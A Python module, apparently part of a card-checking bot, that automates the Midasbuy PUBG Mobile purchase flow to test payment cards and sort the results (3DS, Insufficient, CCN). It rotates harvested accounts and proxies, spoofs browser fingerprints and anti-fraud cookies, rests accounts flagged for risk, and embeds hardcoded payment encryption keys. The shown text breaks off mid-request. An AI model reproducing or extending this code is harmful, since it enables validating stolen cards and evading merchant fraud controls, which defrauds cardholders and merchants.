"""midas_gate.py — Midasbuy PUBG Mobile gateway (based on midsygs288.py v52).

8-step flow exactly as original. Region/currency are driven by /mdset
(player dict) instead of being hardcoded to EG.
Adds: account rotation from midas.txt, dead-account auto-removal,
player name lookup for /mdset, and proper classification of
harvestsharp card-payment responses (3DS / Insufficient / CCN / etc).
"""
import base64, hashlib, json, logging, os, random, re, threading, time
import urllib.parse
from urllib.parse import urlparse, parse_qs

from curl_cffi import requests as curl_requests
from Crypto.Cipher import AES, PKCS1_v1_5
from Crypto.PublicKey import RSA
from Crypto.Util.Padding import pad, unpad

from midas_config import (
    get_country, get_language, get_product,
    set_country, set_language, set_product, reload_config,
)
try:
    from gates.luma import (
        get_cached_bin_info,
        get_available_proxy,
        format_proxy_for_requests,
    )
except Exception:
    def get_cached_bin_info(_): return {}
    def get_available_proxy(ip_only=False): return None
    def format_proxy_for_requests(_): return None

logger = logging.getLogger(__name__)

# ── Constants ─────────────────────────────────────────────────
# COUNTRY مابقاش ثابت — شوف midas_config.py
APP_ID = "1450015065"
BASE = "https://www.midasbuy.com"
UA = ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/152.0.0.0 Mobile Safari/537.36")
# PRODUCT_ID deprecated — شوف self.product (player["product"] أو get_product())
# SHELF_PRODUCT_ID = "1450015065_60_coins_vip_eg"  # fallback فقط


def _shelf_product_id(region: str, product: str = None) -> str:
    """Shelf id يتبع الدولة والمنتج. il/eg/us/... كلهم بنفس النمط."""
    prod = (product or get_product() or "60_coins_vip").lower()
    return f"{APP_ID}_{prod}_{region.lower()}"


# ── Card brand detection (MidasPay "Invalid variant" fix) ──────
_BRAND_CANDIDATES = {
    "visa":       [("visa", "VISA")],
    "mastercard": [("mastercard", "MASTERCARD"),
                   ("mc", "MASTERCARD"),
                   ("master", "MASTERCARD")],
    "amex":       [("amex", "AMEX"), ("americanexpress", "AMEX")],
    "discover":   [("discover", "DISCOVER")],
    "jcb":        [("jcb", "JCB")],
    "unionpay":   [("unionpay", "UNIONPAY"), ("cup", "UNIONPAY")],
}


def _detect_brand(card_number):
    """Detect card brand from the PAN (first digits / BIN)."""
    n = re.sub(r"\D", "", str(card_number or ""))
    if not n:
        return "visa"
    if n[0] == "4":
        return "visa"
    if n[0] == "5":
        return "mastercard"
    if len(n) >= 2 and n[:2] in ("22", "23", "24", "25", "26", "27"):
        return "mastercard"
    if n[:2] in ("34", "37"):
        return "amex"
    if n[:2] in ("60", "65") or n[:4] == "6011":
        return "discover"
    if n[:2] == "35":
        return "jcb"
    if n[:2] == "62":
        return "unionpay"
    return "visa"


def _brand_candidates(card_number):
    return _BRAND_CANDIDATES.get(_detect_brand(card_number),
                                 _BRAND_CANDIDATES["visa"])


AMOUNT = "4799"
MIDAS_ACCOUNTS_FILE = "midas.txt"
MIDAS_SLEEP_FILE = "midas_sleep.json"
MIDAS_SLEEP_SECONDS = 86400  # 24h

# ── Usage cap: كل حساب أخره 5 فحوصات ────────────────────────
PLAYER_FILE = "player.txt"
ACCOUNT_USAGE_FILE = "midas_usage.json"
MAX_CHECKS_PER_ACCOUNT = 5

_usage_lock = threading.Lock()


def _load_usage() -> dict:
    if not os.path.exists(ACCOUNT_USAGE_FILE):
        return {}
    try:
        with open(ACCOUNT_USAGE_FILE, "r", encoding="utf-8") as f:
            d = json.load(f)
        return d if isinstance(d, dict) else {}
    except Exception:
        return {}


def _save_usage(d: dict):
    try:
        tmp = ACCOUNT_USAGE_FILE + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(d, f, ensure_ascii=False, indent=2)
        os.replace(tmp, ACCOUNT_USAGE_FILE)
    except Exception as e:
        logger.warning(f"[midas] save usage failed: {e}")


def _acc_email(acc_str: str) -> str:
    if not acc_str or ":" not in acc_str:
        return ""
    return acc_str.split(":", 1)[0].strip().lower()


def account_checks_used(acc_str: str) -> int:
    with _usage_lock:
        return int(_load_usage().get(_acc_email(acc_str), 0))


def increment_account_usage(acc_str: str, n: int = 1) -> int:
    e = _acc_email(acc_str)
    if not e:
        return 0
    with _usage_lock:
        d = _load_usage()
        d[e] = int(d.get(e, 0)) + n
        _save_usage(d)
        return d[e]


def reset_account_usage():
    with _usage_lock:
        _save_usage({})
    logger.info("[midas] usage counters reset")


def account_is_exhausted(acc_str: str) -> bool:
    return account_checks_used(acc_str) >= MAX_CHECKS_PER_ACCOUNT


# ── player.txt rotation ─────────────────────────────────────
_player_cursor = 0
_player_lock = threading.Lock()


def load_players_txt() -> list:
    """كل سطر: openid أو openid|zoneid"""
    if not os.path.exists(PLAYER_FILE):
        return []
    players = []
    try:
        with open(PLAYER_FILE, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                s = line.strip()
                if not s or s.startswith("#"):
                    continue
                parts = [p.strip() for p in re.split(r"[|/\s]+", s) if p.strip()]
                if not parts or not parts[0].isdigit():
                    continue
                openid = parts[0]
                zoneid = parts[1] if len(parts) > 1 and parts[1].isdigit() else "1"
                players.append({"openid": openid, "zoneid": zoneid})
    except Exception as e:
        logger.warning(f"[midas] load_players_txt: {e}")
    return players


def get_next_player_txt(user_region: str = None, user_currency: str = "",
                        user_product: str = None):
    global _player_cursor
    players = load_players_txt()
    if not players:
        return None
    with _player_lock:
        p = players[_player_cursor % len(players)]
        _player_cursor += 1
    return {
        "openid": p["openid"],
        "zoneid": p["zoneid"],
        "region": (user_region or get_country()).lower(),
        "currency": user_currency or "",
        "product": (user_product or get_product() or "60_coins_vip").lower(),
    }

# Region code → display currency (midasbuy internal)
_REGION_CURRENCY = {
    "eg": "EGP", "il": "ILS", "us": "USD", "eu": "EUR", "gb": "GBP",
    "br": "BRL", "tr": "TRY", "ru": "RUB", "th": "THB", "sg": "SGD",
    "my": "MYR", "id": "IDR", "ph": "PHP", "vn": "VND", "tw": "TWD",
    "hk": "HKD", "jp": "JPY", "kr": "KRW", "in": "INR", "pk": "PKR",
    "sa": "SAR", "ae": "AED",
}


def _fmt_proxy(proxy_str):
    if not proxy_str:
        return None
    try:
        from gates.luma import format_proxy_for_requests
        p = format_proxy_for_requests(proxy_str)
        if p:
            return p
    except Exception:
        pass
    s = proxy_str.strip()
    if "://" in s:
        return {"http": s, "https": s}
    parts = s.split(":")
    if len(parts) == 4:
        ip, port, user, pw = parts
        url = f"http://{user}:{pw}@{ip}:{port}"
    elif len(parts) == 2:
        url = f"http://{parts[0]}:{parts[1]}"
    else:
        return None
    return {"http": url, "https": url}


def _obj2qs(d):
    return "&".join(
        f"{k}={urllib.parse.quote(str(v), safe='')}"
        for k, v in d.items() if v is not None and v != "")


def _strip_jsonp(txt):
    txt = txt.strip()
    m = re.match(r'^[A-Za-z0-9_]*\s*\((.*)\)\s*;?\s*$', txt, re.S)
    return m.group(1) if m else txt


def _region_from_link(link: str) -> str:
    """يستخرج region_code من order_link (IL, EG, US...)."""
    if not link:
        return ""
    try:
        q = parse_qs(urlparse(link).query)
        return (q.get("region_code") or [""])[0].upper()
    except Exception:
        return ""


def _currency_from_link(link: str) -> str:
    if not link:
        return ""
    try:
        q = parse_qs(urlparse(link).query)
        return (q.get("currency") or [""])[0].upper()
    except Exception:
        return ""

class Crypto:
    DK = bytes.fromhex("e044ac6cda6be680b412e4437a20b9541709228fbbed7bf8af6731a01f9f0bca")
    IV = b"1234567890123456"
    MIDASPAY_KEY_PROD = b"2Wozy2aksie1puXU"
    MIDASPAY_KEY_SANDBOX = b"0269bd8009164afc"

    @staticmethod
    def decrypt(ct):
        return unpad(AES.new(Crypto.DK, AES.MODE_CBC, iv=Crypto.IV)
                     .decrypt(bytes.fromhex(ct)), 16)

    @staticmethod
    def rsa_b64(pk_b64, text):
        key = RSA.import_key(base64.b64decode(pk_b64))
        return base64.b64encode(PKCS1_v1_5.new(key).encrypt(text.encode())).decode()

    @staticmethod
    def aes(key, text):
        if len(key) > 32:
            key = key[:32]
        if isinstance(text, str):
            text = text.encode("utf-8")
        return base64.b64encode(
            AES.new(key, AES.MODE_CBC, iv=Crypto.IV).encrypt(pad(text, 16))).decode()

    @staticmethod
    def sig(data, sk, ts):
        raw = json.dumps(data, separators=(',', ':')) + sk + str(ts)
        return hashlib.sha256(raw.encode()).hexdigest()

    @staticmethod
    def midaspay_encrypt(data, sandbox=False):
        key = Crypto.MIDASPAY_KEY_SANDBOX if sandbox else Crypto.MIDASPAY_KEY_PROD
        raw = json.dumps(data, separators=(',', ':'))
        b = raw.encode("utf-8")
        if len(b) % 16:
            b = b + b"\x00" * (16 - len(b) % 16)
        return {"encrypt_msg": AES.new(key, AES.MODE_ECB).encrypt(b).hex(),
                "msg_len": len(raw)}

    @staticmethod
    def midaspay_encrypt_str(text, sandbox=False):
        key = Crypto.MIDASPAY_KEY_SANDBOX if sandbox else Crypto.MIDASPAY_KEY_PROD
        b = text.encode("utf-8")
        if len(b) % 16:
            b = b + b"\x00" * (16 - len(b) % 16)
        return AES.new(key, AES.MODE_ECB).encrypt(b).hex()


# ── Account rotation ─────────────────────────────────────────
_accounts = []
_cursor = 0
_acc_lock = threading.Lock()


def _load_accounts():
    global _accounts
    if not os.path.exists(MIDAS_ACCOUNTS_FILE):
        return []
    with open(MIDAS_ACCOUNTS_FILE, "r", encoding="utf-8", errors="ignore") as f:
        _accounts = [l.strip() for l in f if l.strip() and ":" in l]
    logger.info(f"[midas] loaded {len(_accounts)} accounts")
    return _accounts


def get_next_midas_account():
    global _cursor
    with _acc_lock:
        if not _accounts:
            _load_accounts()
        if not _accounts:
            return None
        acc = _accounts[_cursor % len(_accounts)]
        _cursor += 1
        return acc


def is_midas_account_available():
    if not _accounts:
        _load_accounts()
    return bool(_accounts)


# ── Per-account sleep (SYSTEM_REVIEW → 24h) ──────────────────
_sleep_lock = threading.Lock()


def _load_sleep() -> dict:
    if not os.path.exists(MIDAS_SLEEP_FILE):
        return {}
    try:
        with open(MIDAS_SLEEP_FILE, "r", encoding="utf-8") as f:
            d = json.load(f)
        return d if isinstance(d, dict) else {}
    except Exception:
        return {}


def _save_sleep(d: dict):
    try:
        tmp = MIDAS_SLEEP_FILE + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(d, f, ensure_ascii=False, indent=2)
        os.replace(tmp, MIDAS_SLEEP_FILE)
    except Exception as e:
        logger.warning(f"[midas] save sleep failed: {e}")


def sleep_account(account_str: str, seconds: int = MIDAS_SLEEP_SECONDS,
                  reason: str = "SYSTEM_REVIEW"):
    if not account_str or ":" not in account_str:
        return False
    email = account_str.split(":", 1)[0].strip().lower()
    if not email:
        return False
    until = int(time.time()) + int(seconds)
    with _sleep_lock:
        d = _load_sleep()
        d[email] = {"until": until, "reason": reason,
                    "sleep_seconds": int(seconds),
                    "set_at": int(time.time())}
        _save_sleep(d)
    logger.warning(f"[midas] SLEEP {email} for {seconds}s ({reason})")
    return True


def _account_in_sleep(account_str: str) -> bool:
    if not account_str or ":" not in account_str:
        return False
    email = account_str.split(":", 1)[0].strip().lower()
    rec = _load_sleep().get(email)
    return bool(rec and int(rec.get("until", 0)) > int(time.time()))


def _filter_awake(accounts: list) -> list:
    if not accounts:
        return []
    d = _load_sleep()
    u = _load_usage()
    now = int(time.time())
    awake = []
    for acc in accounts:
        email = _acc_email(acc)
        rec = d.get(email)
        if rec and int(rec.get("until", 0)) > now:
            continue
        if int(u.get(email, 0)) >= MAX_CHECKS_PER_ACCOUNT:
            continue
        awake.append(acc)
    return awake


def get_next_awake_midas_account():
    """Round-robin over the FULL pool, skipping sleeping accounts.

    Cursor advances 1 per call over _accounts (not _filter_awake), so when
    accounts go to sleep, the rotation doesn't get stuck hammering the same
    few survivors.
    """
    global _cursor
    with _acc_lock:
        if not _accounts:
            _load_accounts()
        if not _accounts:
            return None
        total = len(_accounts)
        for _ in range(total):
            acc = _accounts[_cursor % total]
            _cursor += 1
            if _filter_awake([acc]):
                return acc
        return None


def get_awake_accounts_count() -> int:
    if not _accounts:
        _load_accounts()
    return len(_filter_awake(_accounts))


def get_sleeping_accounts() -> list:
    """Return list of (email, until_ts, reason) that are still sleeping."""
    d = _load_sleep()
    now = int(time.time())
    out = []
    for email, rec in d.items():
        if int(rec.get("until", 0)) > now:
            out.append((email, int(rec.get("until", 0)),
                        rec.get("reason", "")))
    out.sort(key=lambda x: x[1])
    return out


def get_exhausted_accounts() -> list:
    """حسابات وصلت الحد (5) — مش نايمة بس مستهلكة."""
    if not _accounts:
        _load_accounts()
    u = _load_usage()
    out = []
    for acc in _accounts:
        e = _acc_email(acc)
        used = int(u.get(e, 0))
        if used >= MAX_CHECKS_PER_ACCOUNT:
            out.append((e, used))
    return out


def remove_player_from_txt(openid: str) -> bool:
    """Delete a player (openid or openid|zoneid) from player.txt."""
    if not openid:
        return False
    try:
        if not os.path.exists(PLAYER_FILE):
            return False
        with open(PLAYER_FILE, "r", encoding="utf-8", errors="ignore") as f:
            lines = f.readlines()
        kept, removed = [], 0
        for line in lines:
            s = line.strip()
            if not s or s.startswith("#"):
                kept.append(line); continue
            parts = re.split(r"[|/\s]+", s)
            if parts and parts[0] == str(openid):
                removed += 1
                continue
            kept.append(line)
        if removed == 0:
            return False
        tmp = PLAYER_FILE + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            f.writelines(kept)
        os.replace(tmp, PLAYER_FILE)
        logger.warning(f"[midas] removed player {openid} from {PLAYER_FILE}")
        return True
    except Exception as e:
        logger.error(f"[midas] remove_player_from_txt({openid}): {e}")
        return False


_DEAD_ACCOUNT_CODES = {2001, 2002, 2003, 2004, 2005, 10060, "2001", "2002", "2003", "10060"}


def _remove_account(account_str, reason=""):
    global _accounts, _cursor
    if not account_str:
        return False
    email = account_str.split(":", 1)[0].strip()
    try:
        with _acc_lock:
            if not os.path.exists(MIDAS_ACCOUNTS_FILE):
                return False
            with open(MIDAS_ACCOUNTS_FILE, "r", encoding="utf-8", errors="ignore") as f:
                lines = f.readlines()
            kept, removed = [], 0
            for line in lines:
                s = line.strip()
                if not s:
                    kept.append(line); continue
                if s.split(":", 1)[0].strip() == email:
                    removed += 1; continue
                kept.append(line)
            if removed == 0:
                return False
            with open(MIDAS_ACCOUNTS_FILE, "w", encoding="utf-8") as f:
                f.writelines(kept)
            _accounts = [l.strip() for l in kept if l.strip() and ":" in l]
            _cursor = 0
        logger.warning(f"[midas] removed account {email} — "
                       f"{len(_accounts)} remaining ({reason})")
        return True
    except Exception as e:
        logger.error(f"[midas] remove_account({email}): {e}")
        return False


# ── Burned-proxy blacklist (in-memory, per-process) ─────────
_BURNED_PROXIES = set()
_BURNED_LOCK = threading.Lock()


def _burn_proxy(proxy_str, reason=""):
    """Mark a proxy as burned — it will not be reused this process."""
    if not proxy_str:
        return
    key = proxy_str.strip()
    with _BURNED_LOCK:
        _BURNED_PROXIES.add(key)
    logger.warning(f"[midas] burned proxy ({reason or 'risk'}): {key[:50]}")
    try:
        from gates.shopify.shopi import remove_dead_proxy
        remove_dead_proxy(key)
    except Exception:
        pass


def _is_burned(proxy_str):
    if not proxy_str:
        return False
    with _BURNED_LOCK:
        return proxy_str.strip() in _BURNED_PROXIES


def _burned_count():
    with _BURNED_LOCK:
        return len(_BURNED_PROXIES)


# ── Midas class ──────────────────────────────────────────────
class Midas:
    def __init__(self, account, player, card, proxy_str=None):
        self.account = dict(account)
        self.player = dict(player)
        self.card = dict(card)

        # Normalize player keys
        if not self.player.get("game_openid"):
            self.player["game_openid"] = self.player.get("openid", "")
        if not self.player.get("role_id"):
            self.player["role_id"] = self.player["game_openid"]
        if not self.player.get("zoneid"):
            self.player["zoneid"] = "1"
        if not self.player.get("server_id"):
            self.player["server_id"] = "1"
        if not self.player.get("username"):
            self.player["username"] = "Player"
        # Region/currency driven by /mdset (player dict), not hardcoded
        _region = (self.player.get("region") or get_country()).lower()
        self.country = _region
        self.player["region"] = _region.upper()
        self.player["currency"] = (
            self.player.get("currency")
            or _REGION_CURRENCY.get(_region, "USD")
        ).upper()
        self.player.setdefault("muid",
            "U" + "".join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=19)))

        kwargs = {"impersonate": "chrome120"}
        p = _fmt_proxy(proxy_str)
        if p:
            kwargs["proxies"] = p
        self.s = curl_requests.Session(**kwargs)
        self.s.headers.update({
            "User-Agent": UA,
            "Accept-Language": "en-US,en;q=0.9,ar-US;q=0.8,ar;q=0.7",
            "sec-ch-ua": '"Brave";v="147", "Not.A/Brand";v="8", "Chromium";v="147"',
            "sec-ch-ua-mobile": "?1",
            "sec-ch-ua-platform": '"Android"',
            "sec-gpc": "1",
        })

        self.ctoken = None
        self.session_key = None
        self.sig_key = ""
        self.params_token = None
        self.device_id = None
        self.mp_token = None
        self.merchant_id = None
        self.new_ctoken = None
        self.payment_order_id = None
        self._link_params = {}
        self._html_usp = {}
        self.card_hash = None
        self.card_mask = None
        self.contract_id = None
        self.product = (self.player.get("product") or get_product() or "60_coins_vip").lower()
        self.shelf_id = _shelf_product_id(self.player["region"], self.product)
        self.ca = AMOUNT

    # ─── step 0: cookies ─────────────────────────────────────
    def step0_create_session(self):
        try:
            self.s.get(
                f"{BASE}/midasbuy/{self.country}/buy/pubgm?lang={get_language()}",
                headers={
                    "sec-fetch-site": "none", "sec-fetch-mode": "navigate",
                    "sec-fetch-dest": "document",
                    "upgrade-insecure-requests": "1",
                }, timeout=30)
        except Exception as e:
            logger.warning(f"[midas] step0: {e}")
            return str(e)

        cookies = {c.name: c.value for c in self.s.cookies.jar}

        self.device_id = cookies.get("midasbuyDeviceId")
        if not self.device_id:
            ts_part = str(int(time.time() * 1000))[3:]
            self.device_id = ts_part + "".join(
                str(random.randint(0, 9)) for _ in range(30 - len(ts_part)))
            self.s.cookies.set("midasbuyDeviceId", self.device_id,
                               domain=".midasbuy.com")

        if not cookies.get("forterToken"):
            hex_part = "".join(random.choice("0123456789abcdef") for _ in range(32))
            ts = int(time.time() * 1000)
            self.s.cookies.set(
                "forterToken", f"{hex_part}_{ts}_72_UDAD43b-mnts-a9-d2_27ck_",
                domain=".midasbuy.com")

        if not cookies.get("UUID"):
            self.s.cookies.set(
                "UUID", "".join(str(random.randint(0, 9)) for _ in range(35)),
                domain=".midasbuy.com")

        for k, v in [
            ("country", self.country), ("select_country", self.country),
            ("shopcode", "midasbuy"), ("select_cookie", "1"),
            ("cookie_control", "1|1|1"),
            ("lc_prefer", json.dumps({self.country: get_language(), "us": "en"})),
            ("accumrecharge_activity_landing_pop", "1"),
        ]:
            if k not in cookies:
                self.s.cookies.set(k, v, domain=".midasbuy.com")

        for path in [f"/midasbuy/{self.country}",
                     f"/midasbuy/{self.country}/buy/pubgm",
                     f"/vip-center?country={self.country}&from=self.midasbuy_saas"]:
            try:
                self.s.get(f"{BASE}{path}", headers={"referer": f"{BASE}/"},
                           timeout=15)
                time.sleep(0.3)
            except Exception:
                pass
        return True

    # ─── step 1: login ───────────────────────────────────────
    def step1_login(self):
        login_url = f"{BASE}/midasbuy/{self.country}/login"
        try:
            r = self.s.get(login_url,
                           headers={"referer": f"{BASE}/midasbuy/{self.country}/buy/pubgm?lang={get_language()}"},
                           timeout=30)
        except Exception as e:
            logger.error(f"[midas] step1 GET: {e}")
            return str(e)

        html = r.text
        ct = re.search(r'xMidasToken[^>]*value="([^"]*)"', html)
        pk = re.search(r'goPublicKey\s*=\s*"([^"]*)"', html)
        sk = re.search(r'sigKey"\s*:\s*"([^"]*)"', html)
        cs = re.search(r'csrftoken[^>]*value="([^"]*)"', html)
        if not ct or not pk:
            logger.error("[midas] step1 parse failed"); return False

        self.ctoken = ct.group(1)
        self.session_key = Crypto.decrypt(self.ctoken)[:32]
        self.sig_key = sk.group(1) if sk else ""

        browser_info = urllib.parse.quote(
            f"018090201453557708179191334860660716,"
            f"linux armv81,true,,{UA},{self.device_id},{get_language()}")

        payload = {
            "password": Crypto.rsa_b64(pk.group(1), self.account["password"]),
            "username": self.account["email"], "type": "email",
            "isrememberme": 1, "country": self.country.upper(),
            "csrftoken": cs.group(1) if cs else "",
            "browser_info": browser_info, "endpoint_type": "h5",
            "action": "login",
        }
        ts = int(time.time())
        body = json.dumps({
            "encrypt_msg": Crypto.aes(self.session_key,
                                       json.dumps(payload, separators=(',', ':'))),
            "ctoken_ver": "1.0.1", "ctoken": self.ctoken,
        }).encode()

        try:
            r = self.s.post(f"{BASE}/midas/usc/v1/123123/emaillogin", data=body,
                            headers={
                                "Accept": "application/json",
                                "Content-Type": "application/json;charset=UTF-8",
                                "Csrftokentime": str(ts),
                                "Csrftokenv2": Crypto.sig(payload, self.sig_key, ts),
                                "Origin": BASE, "Referer": login_url,
                                "versions": "v0.0.0-init",
                                "User-Agent": UA, "x-request-env": "online",
                            }, timeout=30)
            j = r.json()
            if j.get("ret") == 0:
                return True
            logger.warning(f"[midas] login failed: {j}")
            code = j.get("ret")
            if code == 70003 or "risk not allow" in str(j.get("msg", "")).lower():
                sleep_account(f"{self.account['email']}:{self.account['password']}", 86400, reason="RISK_NOT_ALLOW")
                return False
            if code == 70001:
                self.risk_blocked = True
                self.risk_action = "enhance_graphic"
                sleep_account(f"{self.account['email']}:{self.account['password']}", 21600, reason="NEED_VERIFY")
                return False
            if code in _DEAD_ACCOUNT_CODES or \
                    "user name or password is wrong" in str(j.get("msg", "")).lower() or \
                    "user need to reset password" in str(j.get("msg", "")).lower():
                _remove_account(
                    f"{self.account['email']}:{self.account['password']}",
                    reason=f"login ret={code}")
            return False
        except Exception as e:
            logger.error(f"[midas] login err: {e}"); return False

    # ─── step 2: ctoken ──────────────────────────────────────
    def step2_ctoken(self):
        try:
            r = self.s.get(
                f"{BASE}/midasbuy/{self.country}/buy/pubgm"
                f"?adtag=mira.pubgm.activity.purchasegiftmonth&lang={get_language()}",
                timeout=30)
        except Exception:
            return False
        ct = re.search(r'xMidasToken[^>]*value="([^"]*)"', r.text)
        if not ct:
            return False
        self.ctoken = ct.group(1)
        self.session_key = Crypto.decrypt(self.ctoken)[:32]
        return True

    # ─── step 3: getCharac ───────────────────────────────────
    def step3_getcharac(self):
        body = "&".join([
            f"appid={APP_ID}",
            f"openid={self.player['game_openid']}",
            f"zoneid={self.player['zoneid']}",
            f"serverid={self.player['server_id']}",
            f"roleid={self.player['role_id']}",
            f"shopcode=midasbuy", f"country={self.player['region']}",
        ])
        enc = Crypto.aes(self.session_key, body)
        try:
            r = self.s.post(f"{BASE}/interface/getCharac",
                            data={"encrypt_msg": enc, "ctoken": self.ctoken,
                                  "ctoken_ver": "1.0.1", "msg_len": str(len(body))},
                            headers={
                                "referer": f"{BASE}/midasbuy/{self.country}/buy/pubgm",
                                "content-type": "application/x-www-form-urlencoded",
                                "origin": BASE, "x-request-env": "online",
                            }, timeout=30)
            j = r.json()
            logger.info(f"[midas] getCharac: {json.dumps(j, ensure_ascii=False)[:600]}")
            if j.get("ret") == 1101:
                self.risk_blocked = True
                self.risk_action = (j.get("risk_check_data") or {}).get("action") or "validate_graphic"
                logger.warning(f"[midas] getCharac risk 1101 ({self.risk_action}) — abort session")
                return False
            if j.get("ret") != 0:
                logger.warning(f"[midas] getCharac ret={j.get('ret')} — abort")
                return False
            if j.get("info"):
                info = j["info"]
                if info.get("openid"):
                    self.player["pubg_openid"] = info["openid"]
                if info.get("charac_name"):
                    name = info["charac_name"]
                    try:
                        name = urllib.parse.unquote(name)
                    except Exception:
                        pass
                    self.player["username"] = name
                if info.get("zoneid"):
                    self.player["zoneid"] = str(info["zoneid"])
                if info.get("serverid"):
                    self.player["server_id"] = str(info["serverid"])
        except Exception as e:
            err = str(e)
            logger.warning(f"[midas] getCharac: {err[:120]}")
            # Rate-limit signal: JSONDecodeError means CDN returned HTML.
            # Bump a counter so the caller can refresh or abandon.
            if "Expecting value" in err or "JSONDecodeError" in err:
                self._json_fail_streak = getattr(self, "_json_fail_streak", 0) + 1
            else:
                self._json_fail_streak = 0
            return False
        self._json_fail_streak = 0
        return True
    # ─── step 4: shelves ─────────────────────────────────────
    def _scan_variant(self, j):
        """Recursively pull the real shelf_product_id + price for THIS product."""
        want_prefix = APP_ID + "_"
        want = f"_{self.product}_{self.player['region'].lower()}"
        want_suffix = "_" + self.player["region"].lower()
        found = []
        buckets = []  # [(shelf_id, ca)]

        def _norm(v):
            try:
                fv = float(v)
                return str(int(fv)) if fv == int(fv) else str(v)
            except Exception:
                return None

        def walk(x):
            if isinstance(x, dict):
                spid, ca = None, None
                for k, v in x.items():
                    if isinstance(v, str) and v.startswith(want_prefix):
                        spid = v
                        found.append(v)
                    elif k in ("ca", "price", "amount", "sale_price") and ca is None:
                        ca = _norm(v)
                if spid and ca:
                    buckets.append((spid, ca))
                for v in x.values():
                    walk(v)
            elif isinstance(x, list):
                for i in x:
                    walk(i)
            elif isinstance(x, str) and x.startswith(want_prefix):
                found.append(x)

        try:
            walk(j)
        except Exception:
            pass

        if not found:
            return

        # prefer exact product+region, then any product+region, then first
        matched = next((f for f in found if want in f.lower()), None)
        if not matched:
            matched = next((f for f in found if f.lower().endswith(want_suffix)), None)
        self.shelf_id = matched or found[0]

        # ca comes ONLY from the matched product's node
        for sid, ca in buckets:
            if sid == self.shelf_id:
                self.ca = ca
                break

        logger.info(f"[midas] real shelf_id={self.shelf_id} product={self.product} ca={self.ca}")

    def step4_shelves(self):
        try:
            r = self.s.post(f"{BASE}/frontend/api/midasbuy/v1/shelves/query",
                            json={
                                "region": self.player["region"],
                                "currency": self.player["currency"],
                                "app_id": APP_ID, "mid": self.player["muid"],
                                "language": get_language(),
                                "game_openid": self.player["game_openid"],
                                "referrer_id": "midasbuyweb",
                                "role_id": self.player["role_id"],
                                "client_ver": "android",
                                "server_id": self.player["server_id"],
                                "shop_code": "midasbuy",
                                "product_types": ["GameCoins"],
                                "device_id": self.device_id,
                                "user_type_product": 0, "is_vip_product": True,
                                "use_native": True,
                                "shelf_product_id": _shelf_product_id(self.player["region"], self.product),
                                "channel_ids": ["CREDIT_CARD"],
                            },
                            headers={
                                "Authorization": "TXGW-AES-DECRYPTION auth_id=midasbuy",
                                "x-request-env": "online",
                                "Content-Type": "application/json",
                                "Origin": BASE,
                                "Referer": f"{BASE}/midasbuy/{self.country}/buy/pubgm",
                            }, timeout=30)
            j = r.json()
            logger.info(f"[midas] shelves resp: {json.dumps(j, ensure_ascii=False)[:1200]}")
            self.mp_token = j.get("shelf", {}).get("mp_token")
            self._scan_variant(j)
            return bool(self.mp_token)
        except Exception as e:
            logger.warning(f"[midas] shelves: {e}"); return False

    # ─── step 5: merchant ────────────────────────────────────
    def step5_merchant(self):
        ts_ms = int(time.time() * 1000)
        raw = f"www.midasbuy.com_{ts_ms}_{self.player['game_openid']}"
        pagetoken = base64.b64encode(raw.encode()).decode().rstrip("=")
        self.s.cookies.set("pagetoken", pagetoken, domain=".midasbuy.com")

        payload = {
            "appid": APP_ID,
            "game_openid": self.player["game_openid"],
            "role_id": self.player["role_id"],
            "server_id": self.player["server_id"],
            "zoneid": self.player["zoneid"],
            "channel_id": "CREDIT_CARD",
            "mp_token": self.mp_token,
        }
        enc = Crypto.aes(self.session_key, json.dumps(payload, separators=(',', ':')))
        body = json.dumps({
            "encrypt_msg": enc, "ctoken_ver": "1.0.1",
            "ctoken": self.ctoken,
        }).encode()
        try:
            r = self.s.post(f"{BASE}/interface/getMerchantIDByChannelID", data=body,
                            headers={
                                "Accept": "application/json",
                                "Content-Type": "application/json",
                                "Origin": BASE,
                                "Referer": f"{BASE}/midasbuy/{self.country}/buy/pubgm",
                                "x-request-env": "online",
                            }, timeout=30)
            j = r.json()
            for c in j.get("data", {}).get("merchant_configs", []):
                if c.get("merchant_id"):
                    self.merchant_id = c["merchant_id"]; break
            logger.info(f"[midas] merchant_id = {self.merchant_id}")
        except Exception as e:
            logger.warning(f"[midas] merchant: {e}")
        return True

    # ─── step 6: payment page ────────────────────────────────
    def step6_payment_page(self):
        ts_ms = int(time.time() * 1000)
        self.params_token = f"{ts_ms}{self.player['game_openid']}"
        pagetoken = self.s.cookies.get("pagetoken", "")
        inner = {
            "appid": APP_ID,
            "openid": self.player.get("pubg_openid") or self.player["game_openid"],
            "sandbox": "0",
            "pf": "mds_android_browser-v3-android-midasweb-midasbuy-self.midasbuy_saas",
            "platform": "android", "isShelfRule": "1",
            "drm_info": {"groupid": "check_in", "area": "Africa",
                         "country": self.player["region"], "muid": self.player["muid"],
                         "version": "3.0", "midasbuyArea": "Africa"},
            "currency_type": self.player["currency"],
            "country": self.player["region"],
            "session_id": "hy_gameid", "session_type": "st_dummy",
            "role_id": self.player["role_id"],
            "productid": self.shelf_id,
            "origin_product_id": self.product,
            "ca": self.ca, "version": "midasbuy_v2",
            "shelf_product_id": self.shelf_id,
            "quantity": "1",
            "shop_id": "midasbuy",
            "from": "mds_android_browser-v3-android-midasweb-midasbuy-self.midasbuy_saas",
            "channel": "creditcard", "subchannel": "CREDIT_CARD",
            "id": "CREDIT_CARD",
            "productId": _shelf_product_id(self.player["region"], self.product),
            "action": "pay",
            "needAvs": "false", "query_drm": "1", "realChannel": "CREDIT_CARD",
            "username": self.player["username"],
            "useremail": self.account["email"],
            "orderStartTime": str(ts_ms), "buytype": "save",
            "sessionToken": self.s.cookies.get("UUID", ""),
            "pagetoken": pagetoken,
        }
        cencrypt_msg = Crypto.aes(self.session_key,
                                   json.dumps(inner, separators=(',', ':')))
        json_data = json.dumps({
            "cencrypt_msg": cencrypt_msg,
            "ctoken_ver": "1.0.1", "ctoken": self.ctoken,
            "pagetoken": pagetoken,
            "pageid": f"011243990152182848{self.params_token}",
            **inner,
        })
        try:
            r = self.s.post(
                f"{BASE}/h5/overseah5/views/creditcard/index.html",
                params={"paramsToken": self.params_token},
                data={"use_json": "1", "json_data": json_data},
                headers={
